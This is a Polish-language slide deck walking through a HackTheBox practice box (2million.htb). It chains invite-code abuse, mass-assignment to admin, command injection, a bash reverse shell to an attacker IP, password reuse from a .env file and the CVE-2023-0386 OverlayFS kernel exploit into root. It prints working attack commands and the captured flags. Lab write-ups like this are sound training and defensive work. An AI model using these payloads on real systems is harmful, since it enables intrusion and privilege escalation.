---
theme: none
canvasWidth: 1920
aspectRatio: 16/9
fonts:
  provider: none
transition: fade
mdc: true
---

<div class="boot">
  <div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; HackTheBox</div>
  <pre class="banner">Nmap scan report for 2million.htb (10.129.229.66)
Host is up (0.027s latency).
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 (Ubuntu)
80/tcp open  http    nginx</pre>
  <h1>2million<span class="dim">.htb</span></h1>
  <p class="sub">Pełne przejęcie boxa: od kodu zaproszenia do <span class="green">roota</span></p>
  <p class="meta dim">5 słabości złożonych w jeden łańcuch &nbsp;·&nbsp; walkthrough krok po kroku</p>
  <p class="cmd"><span class="green">attacker@tun0</span>:~$ <span class="type">./pwn 2million.htb</span><span class="cur">█</span></p>
</div>

<style scoped>
.boot { height: 100%; padding: 96px 110px; display: flex; flex-direction: column; justify-content: center; }
.banner { align-self: flex-start; font-size: 22px; color: var(--dim); border-left: 3px solid var(--grid); margin-bottom: 48px; }
.boot h1 { font-size: 128px; line-height: 1; color: var(--green); }
.boot .sub { font-size: 40px; margin-top: 18px; }
.boot .meta { font-size: 24px; margin-top: 10px; }
.boot .cmd { font-size: 28px; margin-top: 64px; }
.cur { color: var(--green); animation: blink 1.1s steps(1) infinite; }
@keyframes blink { 50% { opacity: 0; } }
</style>

<!--
2million.htb — jedna z maszyn HackTheBox. Cel: dwie flagi (user i root).
Prowadzę całość z jednej powłoki. Zanim wejdziemy w kroki — rozpoznanie.
-->

---
layout: default
---

<div class="recon">
<div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; <SlideCurrentNo/>/<SlidesTotal/></div>
<h2 class="rtitle">Rozpoznanie — co w ogóle jest otwarte</h2>
<div class="term-label">nmap -p 22,80 -sV &nbsp;+&nbsp; curl -I -H 'Host: 2million.htb'</div>
<table class="ports">
<tr><th>port</th><th>usługa</th><th>obserwacja</th></tr>
<tr><td class="cyan">22/tcp</td><td>OpenSSH 8.9p1</td><td class="dim">tylko hasło/klucz — nic nie mamy</td></tr>
<tr><td class="cyan">80/tcp</td><td>nginx</td><td class="dim">server_tokens off, wymaga <span class="green">Host: 2million.htb</span></td></tr>
</table>
<ul class="facts">
<li>każda nieznana ścieżka → <span class="cyan">301</span> na <span class="green">/404</span> — catch-all, brak sensownego fuzzingu katalogów</li>
<li>aplikacja web + <span class="green">/api/v1</span> to jedyna realna powierzchnia ataku</li>
</ul>
<ResultLine>SSH bez poświadczeń = ślepy zaułek. Całe wejście idzie przez web.</ResultLine>
</div>

<style scoped>
.recon { height: 100%; box-sizing: border-box; padding: 72px 90px; display: flex; flex-direction: column; }
.rtitle { font-size: 46px; margin-bottom: 10px; }
.ports { margin: 28px 0 40px; }
.facts { list-style: none; padding: 0; margin: 0 0 auto; font-size: 30px; display: flex; flex-direction: column; gap: 18px; }
.facts li::before { content: '· '; color: var(--green); }
</style>

<!--
Dwa porty. SSH pyta o hasło/klucz których nie mamy — odkładamy.
nginx ukrywa wersję i wymaga nagłówka Host 2million.htb (vhost).
Nieistniejące ścieżki lecą na /404, więc ślepy fuzzing katalogów jałowy —
czytamy aplikację i jej API zamiast zgadywać.
-->

---
layout: default
---

<div class="map">
  <div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; <SlideCurrentNo/>/<SlidesTotal/></div>
  <h2 class="mtitle">Mapa łańcucha — pięć hopów do roota</h2>

  <div class="chain">
    <div class="hop"><span class="n">1</span><span class="w">zaproszenie</span><span class="g">sesja</span></div>
    <span class="arr">→</span>
    <div class="hop"><span class="n">2</span><span class="w">mass-assign is_admin</span><span class="g">web-admin</span></div>
    <span class="arr">→</span>
    <div class="hop"><span class="n">3</span><span class="w">command injection</span><span class="g">www-data</span></div>
    <span class="arr">→</span>
    <div class="hop"><span class="n">4</span><span class="w">.env — reużycie hasła</span><span class="g">admin · user.txt</span></div>
    <span class="arr">→</span>
    <div class="hop last"><span class="n">5</span><span class="w">CVE-2023-0386</span><span class="g">root · root.txt</span></div>
  </div>

  <div class="legend">
    <div class="hole"><b>Każdy hop wymuszony po stronie serwera.</b> Śmieciowy kod rejestracji → 302 błąd; settings/update i vpn/generate bez sesji → 401. Żadnego kroku nie da się pominąć ani potanić.</div>
  </div>
</div>

<style scoped>
.map { height: 100%; box-sizing: border-box; padding: 80px 80px; display: flex; flex-direction: column; justify-content: center; }
.mtitle { font-size: 46px; margin-bottom: 60px; }
.chain { display: flex; align-items: stretch; gap: 10px; margin-bottom: 64px; }
.hop { flex: 1; background: var(--bg-2); border: 1px solid var(--grid); border-top: 3px solid var(--green); border-radius: 5px; padding: 22px 18px; display: flex; flex-direction: column; gap: 12px; }
.hop .n { font-size: 40px; font-weight: 800; color: var(--green); line-height: 1; }
.hop .w { font-size: 23px; color: var(--amber); }
.hop .g { font-size: 22px; color: var(--fg); margin-top: auto; }
.hop.last { border-top-color: var(--red); }
.hop.last .n { color: var(--red); }
.arr { align-self: center; color: var(--dim); font-size: 34px; }
.legend .hole { font-size: 26px; }
</style>

<!--
Pełny obraz zanim wejdziemy w szczegóły. Pięć słabości, każda osobno drobna,
razem dają ścieżkę anon → root. Ostatni hop czerwony, bo to CVE w kernelu.
Sprawdziłem też, że nic nie da się pominąć: serwer egzekwuje każdy krok.
-->

---
layout: step
step: "01"
at: 1
title: Zaproszenie + konto
tag: jedyny nieautoryzowany endpoint na całym boxie
---

<div class="hole reveal">
Strona zaproszeń ładuje <b>inviteapi.min.js</b> (packer Dean Edwards). Po rozpakowaniu widać <b>/api/v1/invite/verify</b> i <b>how/to/generate</b> — odpowiedź w <b>ROT13</b> zdradza <b>/api/v1/invite/generate</b>. To jedyny endpoint działający bez sesji; reszta API → 401.
</div>

```bash
B=http://10.129.229.66; H='Host: 2million.htb'
CODE=$(curl -s -X POST -H "$H" $B/api/v1/invite/generate \
  | grep -oE '[A-Za-z0-9=]{20,}' | base64 -d)      # np. K8FLU-BDIVW-OZB1I-49I86
curl -s -X POST -H "$H" $B/api/v1/user/register \
  -d "code=$CODE&username=demo&email=d@d.htb&password=Pass1&password_confirmation=Pass1"
curl -s -c cookies.txt -X POST -H "$H" $B/api/v1/user/login \
  -d 'email=d@d.htb&password=Pass1'
```

<ResultLine>Ważna sesja (cookie). Kod jednorazowy — verify go wypala.</ResultLine>

<!--
Słabość po stronie klienta: endpointy ukryte tylko przez spakowany JS.
Rozpakowujemy, znajdujemy generate (ROT13), generujemy kod, zakładamy konto, logujemy.
Rejestracja waliduje kod po stronie serwera — nie ma czego obejść, trzeba przejść.
-->

---
layout: step
step: "02"
at: 2
title: Admin w jednym żądaniu
tag: mass-assignment + brak kontroli uprawnień
---

<div class="hole reveal">
<b>GET /api/v1</b> sam dokumentuje mapę tras — stąd w ogóle znaleźliśmy panel admina. Tańsze obejścia sprawdzone i martwe: <span class="ruled"><s>SQLi</s> (parametryzowane) · <s>0e magic-hash</s> · <s>X-Forwarded-For / X-Admin</s> (401) · <s>verb tampering</s> (405)</span>. Zostaje <b>settings/update</b>: brak sprawdzenia roli <b>i</b> mass-assignable <b>is_admin</b>.
</div>

```bash
curl -s -X PUT -b cookies.txt -H "$H" -H 'Content-Type: application/json' \
  -d '{"email":"d@d.htb","is_admin":1}' \
  $B/api/v1/admin/settings/update
# {"id":..,"username":"demo","is_admin":1}
```

<ResultLine>Jeden PUT i konto demo jest adminem. Zero dodatkowych kroków.</ResultLine>

<!--
Najpierw przymierzyłem tańsze drogi — wszystkie martwe, pokazuję je przekreślone.
settings/update łączy dwa błędy naraz: nie pyta kim jesteś i ufa polu is_admin z ciała żądania.
-->

---
layout: step
step: "03"
at: 3
title: RCE — wstrzyknięcie poleceń
tag: username trafia do polecenia powłoki (www-data)
---

<div class="hole reveal">
Trasy admina są dwie; <b>vpn/generate</b> rzuca się w oczy: username <code>hktr428;sleep 8</code> opóźnia odpowiedź o <b>8&nbsp;s</b> → wstrzyknięcie udowodnione <b>oraklem czasowym</b> jeszcze przed payloadem. Szybkie odczyty bez powłoki: wynik ląduje w <b>CN certyfikatu</b> (base32, bez <code>/</code>).
</div>

```bash
x() { curl -s -X POST -b cookies.txt -H "$H" -H 'Content-Type: application/json' \
  --data-binary "{\"username\":\"\$($1)\"}" $B/api/v1/admin/vpn/generate | grep Subject; }
x 'ls home'                      # → home zawiera: admin

nc -lvnp 9003   # atakujący                  # pełna powłoka:
curl -X POST -b cookies.txt -H "$H" -H 'Content-Type: application/json' \
  -d '{"username":"demo;bash -c \"bash -i >& /dev/tcp/10.10.14.24/9003 0>&1\" &"}' \
  $B/api/v1/admin/vpn/generate
```

<ResultLine>Powłoka jako www-data. Enumeracja rusza z wnętrza boxa.</ResultLine>

<!--
Najpierw oracle: ;sleep 8 realnie opóźnia odpowiedź — mamy wykonanie poleceń.
Do szybkich odczytów exfiltruję przez CN certyfikatu (unika / i spacji).
Gdy jednolinijkowce przestają wystarczać — reverse shell na nc.
-->

---
layout: step
step: "04"
at: 4
title: user.txt — reużycie hasła
tag: hasło z .env == hasło unixowe admina
---

<div class="hole reveal">
Listing <b>/home</b> (przez CN) pokazuje tylko <b>admin</b>, a www-data nie czyta user.txt (<code>test -r</code> → nie) → potrzebny user admin. Sweep webroota znajduje <b>world-readable .env</b> z hasłem do bazy. Reużycie hasła (DB == unix) to klasyka HTB; <code>su</code> czyta hasło ze stdin nawet bez tty.
</div>

```bash
cat /var/www/html/.env              # DB_PASSWORD=SuperDuperPass123

echo SuperDuperPass123 | su - admin -c "cat /home/admin/user.txt"
```

<ResultLine class="flag">user.txt &nbsp;=&nbsp; aecfed32bbb3055fdbf97ef0d6bf39ba</ResultLine>

<!--
www-data nie ma flagi usera — trzeba zostać adminem.
.env leży w webroocie, czytelny dla wszystkich; to samo hasło działa na konto unixowe.
su bierze hasło ze stdin, więc nie potrzeba tty, sshpass ani kluczy.
-->

---
layout: step
step: "05"
at: 5
title: root.txt — CVE-2023-0386 (OverlayFS)
tag: root przez kernel, nie przez misconfig
---

<div class="hole reveal">
Sweep jako www-data czysty: tylko stockowe SUID (brak pkexec → brak PwnKit), zero capabilities, stockowy cron, Dirty&nbsp;Pipe już załatany. Dwa tropy do kernela: <b>/var/mail/admin</b> („OverlayFS / FUSE looks nasty") i <b>uname -r = 5.15.70</b> &lt; 5.15.90 (fix CVE-2023-0386). <span class="dim">su admin niepotrzebny — www-data wystarcza.</span>
</div>

<div class="mech reveal"><span class="amber">Mechanizm:</span> fuse serwuje fałszywy <b>SUID-root</b> plik z mountu <b>nosuid</b> → overlay w user-ns → copy-up wciąga plik do normalnego fs <b>zachowując SUID</b> (to jest CVE) → uruchom → root.</div>

```bash
# atakujący: build poza boxem (gcc na boxie zepsuty), potem serwuj
docker run --rm -v "$PWD/CVE-2023-0386:/src" ubuntu:22.04 bash -c \
  "apt-get update -qq && apt-get install -y -qq gcc make libfuse-dev libcap-dev && cd /src && make"
# box (www-data wystarcza):
./fuse ./ovlcap/lower ./gc &   # NIE 'lowerdir' — exp.c oczekuje 'lower'
sleep 3 && ./exp               # copy-up z SUID → powłoka roota
```

<ResultLine class="flag">root.txt &nbsp;=&nbsp; 3dd24e3bae4fa0c0244e61feae6516be</ResultLine>

<!--
Lokalne misconfigi odpadają po sweepie — zostaje kernel.
Mail admina wprost wskazuje OverlayFS/FUSE, a wersja kernela jest sprzed fixa.
Build robię w kontenerze (gcc na boxie zepsuty) i transferuję binarki; exploit odpala www-data.
-->

---
layout: default
---

<div class="ledger">
  <div class="chrome"><span class="host">2million.htb</span> &nbsp;·&nbsp; <SlideCurrentNo/>/<SlidesTotal/></div>
  <h2 class="ltitle">Podsumowanie — pięć drobnych błędów, jeden łańcuch</h2>

  <table>
    <tr><th>krok</th><th>skąd wiedzieliśmy, że próbować</th><th>słabość</th><th>koszt</th></tr>
    <tr><td class="green">zaproszenie</td><td>spakowany JS ujawnił endpointy; jedyny unauth</td><td>packer po stronie klienta ukrywa 2 trasy</td><td class="dim">2 min</td></tr>
    <tr><td class="green">admin</td><td>dump tras z GET /api/v1; tańsze obejścia martwe</td><td>mass-assign <span class="amber">is_admin</span>, bez kontroli roli</td><td class="dim">1 żądanie</td></tr>
    <tr><td class="green">shell</td><td><code>;sleep 8</code> — orakl czasowy przed payloadem</td><td>username → polecenie powłoki (www-data)</td><td class="dim">1 żądanie</td></tr>
    <tr><td class="green">user flag</td><td>/home → tylko admin; .env w webroocie</td><td>hasło z .env == hasło unixowe admina</td><td class="dim">2 pliki</td></tr>
    <tr><td class="green">root</td><td>mail + kernel 5.15.70; SUID/caps/cron czyste</td><td><span class="amber">CVE-2023-0386</span> OverlayFS</td><td class="dim">1 binarka</td></tr>
  </table>

  <div class="flags">
    <span>user <span class="green">aecfed32bbb3055fdbf97ef0d6bf39ba</span></span>
    <span>root <span class="red">3dd24e3bae4fa0c0244e61feae6516be</span></span>
  </div>
</div>

<style scoped>
.ledger { height: 100%; box-sizing: border-box; padding: 72px 80px; display: flex; flex-direction: column; justify-content: center; }
.ltitle { font-size: 44px; margin-bottom: 36px; }
.flags { margin-top: 44px; display: flex; gap: 64px; font-size: 24px; color: var(--dim); }
.flags .green, .flags .red { font-weight: 700; }
</style>

<!--
Żadna z tych słabości osobno nie oddaje boxa. Dopiero złożone w kolejności dają anon → root.
Obrona: nie ufaj klientowi (packer to nie kontrola dostępu), nigdy nie mass-assign pól uprawnień,
nie reużywaj haseł między bazą a systemem, i aktualizuj kernel — CVE-2023-0386 ma fix w 5.15.90.
-->
